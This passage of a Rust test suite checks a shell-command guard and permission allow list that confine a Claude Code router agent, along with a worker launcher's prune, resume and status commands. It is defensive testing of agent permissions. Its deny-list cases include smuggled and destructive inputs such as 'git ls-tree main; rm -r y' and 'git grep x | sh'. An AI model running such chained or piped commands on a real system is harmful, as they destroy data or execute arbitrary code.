fn router_guard_admits_the_read_only_git_searches() {
    for ok in [
        "git grep -n word main -- src",
        "git grep -n -i -e notes -e refspec main -- scripts/router-gh.sh",
        "git grep -c W6 origin/epic/E-DOCSPLIT -- docs/work",
        "git ls-tree --name-only main docs/backlog/",
        "git ls-tree -r HEAD",
        "git worktree list",
        "git worktree list --porcelain",
        "git branch --list main",
        "git branch --list main epic/E-X",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "git grep -O vim x",
        "git grep -nO vim x",
        "git grep -Ovim x",
        "git grep --open-files-in-pager=vim x",
        "git grep --open-files-in-pager vim x",
        "git grep --open x",
        "git grep --o x",
        "git grep --output=x y",
        "git worktree add x",
        "git worktree prune",
        "git worktree list x",
        "git branch --list -D main",
        "git branch --list main -d",
        "git ls-tree main; rm -r y",
        "git grep x | sh",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// C1, C10 and G1: every permissions.allow line of .claude/settings.json is a shape the guard admits, shown on
/// one example each, and the list holds exactly these lines: router-watch.sh by its five kinds (G1), the
/// read-only git searches (C1) and the launcher's prune (C10).
#[test]
fn settings_allow_only_shapes_the_guard_admits() {
    let examples: Vec<(&str, &str)> = vec![
        ("Bash(gh pr list *)", "gh pr list --state open"),
        ("Bash(gh pr status *)", "gh pr status --json state"),
        ("Bash(gh pr view *)", "gh pr view 12"),
        ("Bash(git branch --all -v)", "git branch --all -v"),
        ("Bash(git branch --all)", "git branch --all"),
        ("Bash(git branch --list *)", "git branch --list main"),
        ("Bash(git branch -a -v)", "git branch -a -v"),
        ("Bash(git branch -a)", "git branch -a"),
        ("Bash(git branch -av)", "git branch -av"),
        ("Bash(git branch -v)", "git branch -v"),
        ("Bash(git branch -va)", "git branch -va"),
        ("Bash(git branch -vv)", "git branch -vv"),
        ("Bash(git diff *)", "git diff main"),
        ("Bash(git grep *)", "git grep -n word main -- src"),
        ("Bash(git log *)", "git log --oneline -5"),
        ("Bash(git ls-tree *)", "git ls-tree --name-only main docs"),
        ("Bash(git show *)", "git show HEAD"),
        ("Bash(git status *)", "git status --short"),
        ("Bash(git worktree list --porcelain)", "git worktree list --porcelain"),
        ("Bash(git worktree list)", "git worktree list"),
        ("Bash(ps -ef)", "ps -ef"),
        ("Bash(ps aux)", "ps aux"),
        ("Bash(scripts/notify-owner.py --check)", "scripts/notify-owner.py --check"),
        ("Bash(scripts/notify-owner.py --dry-run)", "scripts/notify-owner.py --dry-run"),
        ("Bash(scripts/notify-owner.py --send)", "scripts/notify-owner.py --send"),
        ("Bash(scripts/router-app.sh del *)", "scripts/router-app.sh del question/q1"),
        ("Bash(scripts/router-app.sh stage *)", "scripts/router-app.sh stage E-X.W1 building"),
        ("Bash(scripts/router-app.sh start *)", "scripts/router-app.sh start r1"),
        ("Bash(scripts/router-inbox.sh consume *)", "scripts/router-inbox.sh consume abc"),
        ("Bash(scripts/router-inbox.sh init)", "scripts/router-inbox.sh init"),
        ("Bash(scripts/router-inbox.sh status)", "scripts/router-inbox.sh status"),
        ("Bash(scripts/router-inbox.sh watch *)", "scripts/router-inbox.sh watch 60"),
        ("Bash(scripts/router-watch.sh commit *)", "scripts/router-watch.sh commit abc1234"),
        ("Bash(scripts/router-watch.sh merged *)", "scripts/router-watch.sh merged wu/E-X/w1-a epic/E-X"),
        ("Bash(scripts/router-watch.sh pushed *)", "scripts/router-watch.sh pushed epic/E-X"),
        ("Bash(scripts/router-watch.sh signed *)", "scripts/router-watch.sh signed abc1234"),
        ("Bash(scripts/router-watch.sh tagged *)", "scripts/router-watch.sh tagged v1.0.0"),
        ("Bash(scripts/router-worker.sh prune)", "scripts/router-worker.sh prune"),
        ("Bash(scripts/router-worker.sh resume *)", "scripts/router-worker.sh resume w1"),
        ("Bash(scripts/router-worker.sh status)", "scripts/router-worker.sh status"),
        ("Bash(scripts/router-worker.sh status *)", "scripts/router-worker.sh status w1"),
        ("Bash(scripts/router-worker.sh spawn *)", "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus"),
        ("Bash(scripts/router-worker.sh stop *)", "scripts/router-worker.sh stop w1"),
        ("Bash(scripts/router-worker.sh watchdog start *)", "scripts/router-worker.sh watchdog start r1"),
        ("Bash(scripts/router-worker.sh watchdog stop *)", "scripts/router-worker.sh watchdog stop r1"),
        ("Bash(scripts/router-worker.sh worktree add *)", "scripts/router-worker.sh worktree add epic/E-X"),
        ("Bash(scripts/router-worker.sh worktree remove *)", "scripts/router-worker.sh worktree remove wu/E-X/w1-a"),
    ];
    let mut allow: Vec<String> = settings()["permissions"]["allow"].as_array().unwrap().iter().map(|a| a.as_str().unwrap().to_string()).collect();
    allow.sort();
    let mut want: Vec<String> = examples.iter().map(|(a, _)| a.to_string()).collect();
    want.sort();
    assert_eq!(allow, want, "permissions.allow differs from the shapes the guard admits");
    for (line, ex) in &examples {
        let inner = line.strip_prefix("Bash(").unwrap().strip_suffix(')').unwrap();
        match inner.strip_suffix(" *") {
            Some(prefix) => assert!(ex.starts_with(&format!("{prefix} ")), "{line}: example {ex:?}"),
            None => assert_eq!(&inner, ex, "{line}"),
        }
        assert_eq!(bash(ex), None, "{line}: the guard refuses its example {ex:?}");
    }
}

/// C10: the guard admits the launcher's prune, bare.
#[test]
fn router_guard_admits_prune_bare() {
    assert_eq!(bash("scripts/router-worker.sh prune"), None);
    for no in ["scripts/router-worker.sh prune x", "scripts/router-worker.sh prune --all", "scripts/router-worker.sh prunex"] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// G2: the router agent file binds the tools and points to the guard and UC-ROUTE-6 for the shapes,
/// instead of a hand list that drifts (it had dropped router-inbox.sh).
#[test]
fn router_agent_file_points_to_the_guard_instead_of_listing_shapes() {
    let md = std::fs::read_to_string(root().join(".claude/agents/router.md")).unwrap();
    let body = md.splitn(3, "---").nth(2).unwrap();
    assert!(body.contains("scripts/router-guard.jq") && body.contains("UC-ROUTE-6"), "{body}");
    for listed in ["router-app.sh start", "notify-owner.py --check", "worktree add|remove", "watchdog start|stop", "router-watch.sh"] {
        assert!(!body.contains(listed), "router.md still lists {listed:?}");
    }
}

/// G4: on DSH the router makes worktrees itself (owner, 2026-11-28); project-router no longer says the
/// preset denies it.
#[test]
fn project_router_lets_the_router_make_worktrees_on_dsh() {
    let s = std::fs::read_to_string(root().join(".claude/skills/project-router/SKILL.md")).unwrap();
    assert!(!s.contains("preset denies"), "project-router still says the DSH preset denies worktrees");
}

/// The watchdog's own row and a transcript whose first record is `age_h` hours old, under `home`.
fn watchdog_row(l: &Launcher, home: &Path, age_h: u64) -> serde_json::Value {
    let s = sid(90);
    let dir = home.join(".claude/projects/-w");
    std::fs::create_dir_all(&dir).unwrap();
    let start = chrono_like(std::time::SystemTime::now() - Duration::from_secs(age_h * 3600));
    let first = serde_json::json!({"type": "user", "timestamp": start, "message": {"role": "user", "content": "start"}}).to_string();
    let next =
        serde_json::json!({"type": "assistant", "timestamp": chrono_like(std::time::SystemTime::now()), "message": {"role": "assistant", "content": []}})
            .to_string();
    std::fs::write(dir.join(format!("{s}.jsonl")), format!("{first}\n{next}\n")).unwrap();
    serde_json::json!({"id": "wd00", "sessionId": s, "name": "watchdog-r1", "cwd": l.main, "kind": "background", "status": "busy"})
}

/// An ISO 8601 UTC timestamp with milliseconds, as Claude Code writes them (civil-from-days, no clock tool).
fn chrono_like(t: std::time::SystemTime) -> String {
    let secs = t.duration_since(std::time::UNIX_EPOCH).unwrap().as_secs() as i64;
    let (days, rem) = (secs.div_euclid(86_400), secs.rem_euclid(86_400));
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = yoe + era * 400 + i64::from(m <= 2);
    format!("{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}.000Z", rem / 3600, rem % 3600 / 60, rem % 60)
}

/// C6: the watchdog's recurring schedule ends after 7 days (backlog R29); from day 6 its facts tell the
/// router to restart it, read from its own transcript's first record.
#[test]
fn watchdog_facts_warn_a_day_before_the_schedule_ends() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let warn = "Schedule ends in under a day: restart the watchdog (watchdog stop r1, then watchdog start r1).";
    for (age_h, warned) in [(1, false), (5 * 24, false), (6 * 24 + 1, true), (7 * 24 - 1, true)] {
        let mut rows = vec![router_row(&l)];
        rows.push(watchdog_row(&l, h, age_h));
        l.set_sessions(&rows);
        let out = facts(&l, h);
        assert!(out.starts_with("Report to r1.\n"), "{out}");
        assert_eq!(out.contains(warn), warned, "age {age_h}h: {out}");
    }
}

/// A WU worktree of the launcher fixture: `wu/E-X/<slug>` cut off epic/E-X by the launcher, with one commit.
fn wu_worktree(l: &Launcher, slug: &str) -> PathBuf {
    let (ok, out) = l.run(&["worktree", "add", &format!("wu/E-X/{slug}")]);
    assert!(ok, "{out}");
    let p = PathBuf::from(field(&out, "path="));
    std::fs::write(p.join(format!("{slug}.txt")), "x\n").unwrap();
    git(&p, &["add", "."]);
    git(&p, &["commit", "-qm", slug]);
    p
}

/// C11 (owner, 2026-11-28: "Watch dog should watch the dead / obsolete worktrees / workers and report to
/// the router to close"): after the worker blocks the facts carry a Close block - a worker still on a
/// branch merged into its base, a merged worktree with no worker, a worktree whose directory is gone -
/// each with the command that closes it; an unmerged or fresh worktree is not named.
#[test]
fn watchdog_facts_name_what_the_router_should_close() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let busy = wu_worktree(&l, "busy");
    let idle = wu_worktree(&l, "idle");
    let open = wu_worktree(&l, "open");
    let gone = wu_worktree(&l, "gone");
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/fresh"]);
    assert!(ok, "{out}");
    for b in ["busy", "idle"] {
        git(&l.main, &["checkout", "-q", "epic/E-X"]);
        git(&l.main, &["merge", "-q", "--no-ff", "-m", b, &format!("wu/E-X/{b}")]);
        git(&l.main, &["checkout", "-q", "main"]);
    }
    std::fs::remove_dir_all(&gone).unwrap();
    let mut rows = l.sessions();
    let mut w = worker_row(&l, h, "e-x-busy", &sid(11), serde_json::json!({"status": "busy"}), Some(1), &[]);
    w["cwd"] = busy.to_str().unwrap().into();
    rows.push(w);
    let mut w = worker_row(&l, h, "e-x-open", &sid(12), serde_json::json!({"status": "busy"}), Some(1), &[]);
    w["cwd"] = open.to_str().unwrap().into();
    rows.push(w);
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let mut close: Vec<&str> = out.lines().skip_while(|l| *l != "Close:").skip(1).collect();
    close.sort();
    let mut want: Vec<String> = vec![
        "wu/E-X/busy: merged into epic/E-X, worker e-x-busy still runs - stop e-x-busy".to_string(),
        "wu/E-X/idle: merged into epic/E-X, no worker - worktree remove wu/E-X/idle".to_string(),
        format!("{}: directory gone - prune", gone.display()),
    ];
    want.sort();
    assert_eq!(close, want.iter().map(String::as_str).collect::<Vec<_>>(), "{out}");
    assert!(!out.contains("wu/E-X/open:") && !out.contains("wu/E-X/fresh:"), "{out}");
    assert!(idle.exists());
    // nothing to close: no Close block at all
    let l2 = watchdog_launcher();
    assert!(!facts(&l2, h).contains("Close:"));
}

/// C10 (owner, 2026-11-28; Q3 ruled: leftovers only): prune clears what dead workers and removed worktrees
/// leave - git's record of a worktree whose directory is gone, the brief copies of sessions no longer
/// listed, and launch locks older than 10 minutes - and keeps a live worker's brief, a fresh lock, every
/// worktree directory and every branch.
#[test]
fn prune_clears_only_the_leftovers_of_gone_workers_and_worktrees() {
    let l = launcher();
    let brief = ".router/briefs/b.md";
    assert!(l.run(&["spawn", "gone", l.wt.to_str().unwrap(), brief, "opus"]).0);
    assert!(l.run(&["spawn", "live", l.wt2.to_str().unwrap(), brief, "opus"]).0);
    let rows: Vec<serde_json::Value> = l.sessions().into_iter().filter(|r| r["name"] != "gone").collect();
    l.set_sessions(&rows);
    assert_eq!((brief_copies(&l.wt).len(), brief_copies(&l.wt2).len()), (1, 1));
    git(&l.main, &["worktree", "add", "-q", "../wt3", "-b", "w3"]);
    let wt3 = l.main.parent().unwrap().join("wt3");
    std::fs::remove_dir_all(&wt3).unwrap();
    let runs = l.main.join(".router/runs");
    let (old, fresh) = (runs.join(".lock-old"), runs.join(".lock-fresh"));
    std::fs::create_dir_all(&old).unwrap();
    std::fs::create_dir_all(&fresh).unwrap();
    std::fs::File::open(&old).unwrap().set_modified(std::time::SystemTime::now() - Duration::from_secs(11 * 60)).unwrap();

    let (ok, out) = l.run(&["prune"]);
    assert!(ok, "{out}");
    assert_eq!(out, "PRUNED worktrees=1 briefs=1 locks=1\n");
    assert!(brief_copies(&l.wt).is_empty() && brief_copies(&l.wt2).len() == 1, "{out}");
    assert!(!old.exists() && fresh.exists());
    let listed = String::from_utf8(git(&l.main, &["worktree", "list", "--porcelain"]).stdout).unwrap();
    assert!(!listed.contains("wt3") && listed.contains(l.wt.to_str().unwrap()), "{listed}");
    assert!(git(&l.main, &["show-ref", "--verify", "-q", "refs/heads/w3"]).status.success(), "prune deleted a branch");
    assert!(calls(&l.state).iter().all(|(_, c)| c[0] != "stop" && c[0] != "rm"), "prune stopped a session");

    let (ok, out) = l.run(&["prune"]);
    assert!(ok && out == "PRUNED worktrees=0 briefs=0 locks=0\n", "{out}");
    let (ok, out) = l.run(&["prune", "x"]);
    assert!(!ok && out.contains("prune takes no argument"), "{out}");
}

// ---- E-WSANDBOX.W5: resume a stopped worker by name, read the fleet's context and cache, one reuse rule ----

/// The transcript Claude Code keeps for session `sid` of a worker run in `wt` (the project dir is the
/// path with every character but a letter or a digit made `-`), under the launcher's HOME.
fn transcript_path(l: &Launcher, wt: &Path, sid: &str) -> PathBuf {
    let slug: String = wt.to_str().unwrap().chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '-' }).collect();
    l.state.join("home/.claude/projects").join(slug).join(format!("{sid}.jsonl"))
}

fn write_transcript(l: &Launcher, wt: &Path, sid: &str, lines: &[String]) {
    let t = transcript_path(l, wt, sid);
    std::fs::create_dir_all(t.parent().unwrap()).unwrap();
    std::fs::write(t, lines.join("\n") + "\n").unwrap();
}

/// One assistant record as a transcript holds it: its usage (input, cache write labelled by its
/// lifetime, cache read) and its timestamp.
fn usage(ts: &str, input: u64, write: u64, read: u64, ttl: &str, sidechain: bool) -> String {
    let (h, m) = if ttl == "1h" { (write, 0) } else { (0, write) };
    serde_json::json!({"type": "assistant", "isSidechain": sidechain, "timestamp": ts, "message": {"role": "assistant",
        "content": [{"type": "text", "text": "ok"}],
        "usage": {"input_tokens": input, "cache_creation_input_tokens": write, "cache_read_input_tokens": read, "output_tokens": 7,
            "cache_creation": {"ephemeral_1h_input_tokens": h, "ephemeral_5m_input_tokens": m}}}})
    .to_string()
}

fn user_line(ts: &str) -> String {
    serde_json::json!({"type": "user", "isSidechain": false, "timestamp": ts, "message": {"role": "user", "content": "go"}}).to_string()
}

/// The argv of the latest background session started under `name`.
fn bg_argv(state: &Path, name: &str) -> Vec<String> {
    calls(state)
        .into_iter()
        .rfind(|(_, a)| a[0] == "--bg" && a.windows(2).any(|w| w[0] == "-n" && w[1] == name))
        .unwrap_or_else(|| panic!("no session started for {name}"))
        .1
}

/// Spawn `name` in `wt` with `extra`, stop it, and leave it a transcript: its session id and spawn argv.
fn spawn_and_stop(l: &Launcher, name: &str, wt: &Path, extra: &[&str]) -> (String, Vec<String>) {
    let mut args = vec!["spawn", name, wt.to_str().unwrap(), ".router/briefs/b.md", "opus"];
    args.extend(extra);
    let (ok, out) = l.run(&args);
    assert!(ok, "{out}");
    let sid = field(&out, "session=").to_string();
    let argv = bg_argv(&l.state, name);
    l.stop(name);
    write_transcript(l, wt, &sid, &[user_line("2027-01-15T07:00:00Z"), usage("2027-01-15T07:00:05Z", 3, 30000, 0, "1h", false)]);
    (sid, argv)
}

/// The run dirs recorded under exactly `name` whose mode is `mode`.
fn runs_of(l: &Launcher, name: &str, mode: &str) -> Vec<PathBuf> {
    let re = regex::Regex::new(&format!(r"^{}-[0-9]{{14}}-[0-9]+-{mode}$", regex::escape(name))).unwrap();
    std::fs::read_dir(l.main.join(".router/runs"))
        .unwrap()
        .map(|e| e.unwrap().path())
        .filter(|p| re.is_match(p.file_name().unwrap().to_str().unwrap()))
        .collect()
}

/// The main checkout's committed config with `edit` applied to its text, as the launcher's new HEAD.
fn commit_edited_config(l: &Launcher, edit: impl Fn(String) -> String) -> String {
    let before = std::fs::read_to_string(l.main.join(".keel/config.toml")).unwrap();
    l.commit_config(Some(&edit(before.clone())));
    before
}

/// E-WSANDBOX.W5 (owner request 2026-11-26): `resume <name>` brings back the last stopped session of
/// that name with the argv a spawn of it builds now - the one flag builder - plus `--resume <its id>`
/// before the mode, and a fixed resume prompt last. A review run comes back with its review grant (the
/// owner's comment 2026-11-28: not resuming a reviewer is an instruction, not a check). The resume has
/// a run dir of its own holding the session, and stop cleans its brief copy as it cleans a spawn's.
#[test]
fn resume_rebuilds_the_spawn_argv_and_adds_only_the_recorded_session() {
    let l = launcher();
    for (name, extra) in [("r1", vec![]), ("r2", vec!["--role", "planner"]), ("r3", vec!["--permission-mode", "plan"]), ("r4", vec!["--review"])] {
        let (sid, spawned) = spawn_and_stop(&l, name, &l.wt, &extra);
        let (ok, out) = l.run(&["resume", name]);
        assert!(ok && out.starts_with(&format!("RESUMED name={name} ")), "{out}");
        assert_eq!(field(&out, "session="), sid, "{out}");
        assert_eq!(field(&out, "worktree="), l.wt.to_str().unwrap());
        let resumed = bg_argv(&l.state, name);
        let i = resumed.iter().position(|x| x == "--resume").unwrap_or_else(|| panic!("{name}: no --resume in {resumed:?}"));
        assert_eq!(resumed[i + 1], sid);
        assert_eq!(resumed[resumed.len() - 3], "--permission-mode", "{name}: the prompt must follow the mode: {resumed:?}");
        let mut rebuilt = resumed.clone();
        rebuilt.drain(i..i + 2);
        assert_eq!(rebuilt[..rebuilt.len() - 1], spawned[..spawned.len() - 1], "{name}: a resume rebuilds the spawn's flags");
        let prompt = resumed.last().unwrap();
        assert!(prompt.starts_with("You are resumed by the launcher after a stop. Read "), "{prompt}");
        assert!(prompt.contains(&format!("git rev-parse --show-toplevel must print {}", l.wt.to_str().unwrap())), "{prompt}");
        let copy = field(&out, "brief=");
        assert!(copy.starts_with(l.wt.to_str().unwrap()) && prompt.contains(copy), "{out}");
        assert_eq!(std::fs::read_to_string(copy).unwrap(), "do the thing\n");
        let dirs = runs_of(&l, name, "resume");
        assert_eq!(dirs.len(), 1, "{name}: {dirs:?}");
        assert_eq!(std::fs::read_to_string(dirs[0].join("session")).unwrap().trim(), sid);
        assert_eq!(std::fs::read_to_string(dirs[0].join("model")).unwrap().trim(), "opus");
        assert_eq!(std::fs::read_to_string(runs_of(&l, name, "spawn")[0].join("model")).unwrap().trim(), "opus");
        assert_eq!(l.starts(name), 2, "{name}");
        l.stop(name);
    }
    assert!(brief_copies(&l.wt).is_empty(), "stop left a resumed worker's brief copy: {:?}", brief_copies(&l.wt));
    // a second resume takes the newest run, the resume's own
    let (ok, out) = l.run(&["resume", "r1"]);
    assert!(ok && out.starts_with("RESUMED name=r1 "), "{out}");
    assert_eq!(runs_of(&l, "r1", "resume").len(), 2);
}

/// E-WSANDBOX.W5: every refusal comes before any start - the shape, no run of exactly that name (w5
/// never takes w5-fix's), a live session, no transcript, a changed brief snapshot, an effort or mode
/// the committed policy no longer admits, a worktree off the run's branch, and no persona.
#[test]
fn resume_refuses_what_it_cannot_rebuild_before_any_start() {
    let l = launcher();
    let refused = |args: &[&str], why: &str| {
        let before = calls(&l.state).iter().filter(|(_, a)| a[0] == "--bg").count();
        let (ok, out) = l.run(args);
        assert!(!ok && out.contains(why), "{args:?}: expected {why:?} in {out}");
        assert_eq!(calls(&l.state).iter().filter(|(_, a)| a[0] == "--bg").count(), before, "{args:?} started a session");
    };
    refused(&["resume"], "resume <name>");
    refused(&["resume", "r1", "x"], "resume <name>");
    refused(&["resume", "R1"], "bad name");
    refused(&["resume", "watchdog-r"], "reserved for the watchdog");
    refused(&["resume", "r1"], "no stopped run of r1");

    assert!(l.run(&["spawn", "p-fix", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    l.stop("p-fix");
    refused(&["resume", "p"], "no stopped run of p");

    assert!(l.run(&["spawn", "r1", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    refused(&["resume", "r1"], "worker r1 is still running");
    l.stop("r1");
    refused(&["resume", "r1"], "no transcript");

    spawn_and_stop(&l, "b1", &l.wt, &[]);
    let snap = runs_of(&l, "b1", "spawn")[0].clone();
    std::fs::set_permissions(&snap, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::set_permissions(snap.join("brief.md"), std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();
    std::fs::write(snap.join("brief.md"), "do another thing\n").unwrap();
    refused(&["resume", "b1"], "no longer matches its sha256");

    spawn_and_stop(&l, "e1", &l.wt, &[]);
    let kept = commit_edited_config(&l, |c| {
        c.replace("worker_efforts = [\"low\", \"high\"]", "worker_efforts = [\"high\"]")
            .replace("worker_default_effort = \"low\"", "worker_default_effort = \"high\"")
    });
    refused(&["resume", "e1"], "effort must be one of: high ([router] worker_efforts in .keel/config.toml): spawn a fresh worker");
    l.commit_config(Some(&kept));

    spawn_and_stop(&l, "m1", &l.wt, &[]);
    let kept = commit_edited_config(&l, |c| c.replace("worker_permission_mode = \"auto\"", "worker_permission_mode = \"plan\""));
    refused(
        &["resume", "m1"],
        "permission mode auto is wider than the policy's plan ([router] worker_permission_mode in .keel/config.toml): spawn a fresh worker",
    );
    l.commit_config(Some(&kept));

    spawn_and_stop(&l, "g1", &l.wt2, &[]);
    git(&l.wt2, &["checkout", "-q", "-b", "other"]);
    refused(&["resume", "g1"], "on other, not the run's w2");
    git(&l.wt2, &["checkout", "-q", "w2"]);

    spawn_and_stop(&l, "q1", &l.wt2, &[]);
    std::fs::remove_file(l.wt2.join(".claude/agents/worker.md")).unwrap();
    refused(&["resume", "q1"], "no worker persona");
    git(&l.wt2, &["checkout", "-q", "--", ".claude/agents/worker.md"]);
    let (ok, out) = l.run(&["resume", "q1"]);
    assert!(ok && out.starts_with("RESUMED name=q1 "), "{out}");
}

/// E-WSANDBOX close, review round 1 finding 4: a transcript the launcher cannot read is named
/// usage=unreadable, never usage=none (the word for a worker before its first real answer), so the
/// reuse rule refuses to judge that worker instead of taking it for a fresh, empty one.
#[test]
fn status_names_a_transcript_it_cannot_read() {
    let l = launcher();
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let sid = field(&out, "session=").to_string();
    write_transcript(&l, &l.wt, &sid, &[usage("2027-01-15T07:00:00Z", 1, 1000, 0, "5m", false)]);
    let path = transcript_path(&l, &l.wt, &sid);
    std::fs::set_permissions(&path, std::os::unix::fs::PermissionsExt::from_mode(0o000)).unwrap();
    let (ok, out) = l.run_env(&["status", "a"], &[("ROUTER_NOW", "1800000000")]);
    let _ = std::fs::set_permissions(&path, std::os::unix::fs::PermissionsExt::from_mode(0o644));
    assert!(ok, "{out}");
    assert!(out.contains("usage=unreadable"), "an unreadable transcript was not named: {out}");
}

/// E-WSANDBOX.W5 (owner rulings 2026-11-26, rule 4): `status` reads each worker's context and cache
/// state from its transcript's assistant usage records and timestamps alone, newest run first: context
/// is the last record's input + cache write + cache read, the peak the largest, idle the minutes since
/// the last record, the lifetime that of the newest cache write (1h or 5m), warm while idle is under
/// it, and whether the context fits the ceiling for that state. A sidechain record is not the
/// worker's context. The clock is ROUTER_NOW (2027-01-15T08:00:00Z here).
#[test]
fn status_reads_context_and_cache_from_usage_records_at_a_fixed_clock() {
    let l = launcher();
    let now = [("ROUTER_NOW", "1800000000")];
    let spawn = |name: &str| {
        let (ok, out) = l.run(&["spawn", name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
        assert!(ok, "{out}");
        field(&out, "session=").to_string()
    };
    let a = spawn("a");
    write_transcript(
        &l,
        &l.wt,
        &a,
        &[
            user_line("2027-01-15T06:29:00Z"),
            usage("2027-01-15T06:30:00.250Z", 3, 20000, 0, "1h", false),
            usage("2027-01-15T07:00:00Z", 1, 900000, 0, "5m", true),
            usage("2027-01-15T07:30:00Z", 2, 1000, 150000, "1h", false),
            user_line("2027-01-15T07:31:00Z"),
        ],
    );
    let b = spawn("b");
    l.stop("b");
    write_transcript(&l, &l.wt, &b, &[usage("2027-01-15T07:10:00Z", 5, 260000, 0, "5m", false), usage("2027-01-15T07:50:00Z", 0, 0, 250000, "5m", false)]);
    let c = spawn("c");
    l.stop("c");
    let d = spawn("d");
    write_transcript(&l, &l.wt, &d, &[user_line("2027-01-15T07:59:00Z")]);

    let want = [
        format!("STATUS name=d state=idle session={d} usage=none"),
        format!("STATUS name=c state=stopped session={c} transcript=none"),
        format!("STATUS name=b state=stopped session={b} context=250000 peak=260005 idle=10m cache=cold ttl=5m cold-max=200000 warm-max=400000 fits=no"),
        format!("STATUS name=a state=idle session={a} context=151002 peak=151002 idle=30m cache=warm ttl=1h cold-max=200000 warm-max=400000 fits=yes"),
    ];
    // newest run first, by the run dir's second; these four may share one, so the lines are compared as a set
    let (ok, out) = l.run_env(&["status"], &now);
    assert!(ok, "{out}");
    let mut got: Vec<&str> = out.lines().collect();
    got.sort();
    let mut sorted: Vec<&str> = want.iter().map(String::as_str).collect();
    sorted.sort();
    assert_eq!(got, sorted, "{out}");
    // status is read-only: it starts, stops and removes nothing
    assert!(calls(&l.state).iter().rev().take_while(|(_, a)| a[0] != "--bg" && a[0] != "stop").all(|(_, a)| a[0] == "agents"));
    let (ok, out) = l.run_env(&["status", "a"], &now);
    assert!(ok, "{out}");
    assert_eq!(out.lines().collect::<Vec<_>>(), [want[3].as_str()]);
    // a 1h write still warm at 59 minutes, cold at 60
    for (clock, cache) in [("1800001740", "cache=warm"), ("1800001800", "cache=cold")] {
        let (ok, out) = l.run_env(&["status", "a"], &[("ROUTER_NOW", clock)]);
        assert!(ok && out.contains(cache), "{clock}: {out}");
    }
    let (ok, out) = l.run_env(&["status", "x"], &now);
    assert!(!ok && out.contains("no recorded run of x"), "{out}");
    for args in [vec!["status", "a", "b"], vec!["status", "A"]] {
        assert!(!l.run_env(&args, &now).0, "{args:?}");
    }
    let (ok, out) = l.run_env(&["status"], &[("ROUTER_NOW", "soon")]);
    assert!(!ok && out.contains("ROUTER_NOW"), "{out}");
    // status needs the ceilings; spawn does not
    commit_edited_config(&l, |c| c.lines().filter(|x| !x.starts_with("reuse_max_context_")).collect::<Vec<_>>().join("\n") + "\n");
    let (ok, out) = l.run_env(&["status"], &now);
    assert!(!ok && out.contains("reuse_max_context_cold"), "{out}");
    assert!(l.run(&["spawn", "e", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
}

/// E-WSANDBOX.W5 (open question 2, default): the two reuse ceilings are `[router]` keys of digits,
/// given together, the warm one not below the cold one; anything else refuses the whole policy, as the
/// reader does for every other key.
#[test]
fn the_reuse_ceilings_are_two_digit_keys_given_together_warm_not_below_cold() {
    let l = launcher();
    let spawn = |name: &str| l.run(&["spawn", name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    let base = std::fs::read_to_string(l.main.join(".keel/config.toml")).unwrap();
    assert!(base.contains("reuse_max_context_cold = 200000\nreuse_max_context_warm = 400000\n"), "the fixture lacks the ceilings");
    let without = base.replace("reuse_max_context_cold = 200000\nreuse_max_context_warm = 400000\n", "");
    l.commit_config(Some(&without));
    let (ok, out) = spawn("s0");
    assert!(ok, "spawn needs no ceilings: {out}");
    for (i, bad) in [
        "reuse_max_context_cold = 200000\nreuse_max_context_cold = 200000\nreuse_max_context_warm = 400000\n",
        "reuse_max_context_cold = \"200000\"\nreuse_max_context_warm = 400000\n",
        "reuse_max_context_cold = 0\nreuse_max_context_warm = 400000\n",
        "reuse_max_context_cold = 0200000\nreuse_max_context_warm = 400000\n",
        "reuse_max_context_cold = 200000\nreuse_max_context_warm = 100000\n",
        "reuse_max_context_cold = 200000\n",
        "reuse_max_context_warm = 400000\n",
        "reuse_max_context_cold = 2e5\nreuse_max_context_warm = 400000\n",
    ]
    .iter()
    .enumerate()
    {
        l.commit_config(Some(&base.replace("reuse_max_context_cold = 200000\nreuse_max_context_warm = 400000\n", bad)));
        let (ok, out) = spawn(&format!("s{}", i + 1));
        assert!(!ok && out.contains("no worker policy"), "{bad:?}: {out}");
    }
    l.commit_config(Some(&base.replace("reuse_max_context_warm = 400000", "reuse_max_context_warm = 200000")));
    assert!(spawn("s9").0, "warm equal to cold is admitted");
}

/// E-WSANDBOX.W5: the router may resume a worker and read status by name, in plain words, and nothing
/// wider: no session id, path, second name, option, quote or separator.
#[test]
fn router_guard_admits_resume_and_status_by_name_alone() {
    for ok in [
        "scripts/router-worker.sh resume w1",
        "scripts/router-worker.sh resume e-wsandbox-w5-build",
        "scripts/router-worker.sh status",
        "scripts/router-worker.sh status w1",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "scripts/router-worker.sh resume",
        "scripts/router-worker.sh resume w1 0b8a4f4e-1c2d-4e5f-8a9b-0c1d2e3f4a5b",
        "scripts/router-worker.sh resume ../w1",
        "scripts/router-worker.sh resume W1",
        "scripts/router-worker.sh resume -w1",
        "scripts/router-worker.sh resume w1 --effort high",
